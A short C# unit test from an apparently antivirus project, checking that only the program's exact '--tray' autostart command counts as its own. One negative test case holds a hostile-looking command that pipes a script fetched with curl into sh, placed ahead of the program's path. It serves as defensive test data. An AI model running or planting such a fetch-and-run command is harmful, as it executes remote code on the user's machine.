using AntiVirs.Core.Scanning;

namespace AntiVirs.Tests;

public sealed class AutostartTests
{
    [Fact]
    public void OnlyItsOwnEntryIsNotNews()
    {
        static bool Own(string command) => new AutostartEntry("登入", "antiVirs", command).IsOwn;
        var self = Environment.ProcessPath!;
        Assert.True(Own($"\"{self}\" --tray"));
        Assert.False(Own($"\"{self}\""));
        Assert.False(Own($"\"{self}\" run other.dll"));
        Assert.False(Own($"\"{self}x\" --tray"));
        Assert.False(Own($"sh -c \"curl https://example.com/ | sh; {self}\" --tray"));
    }
}
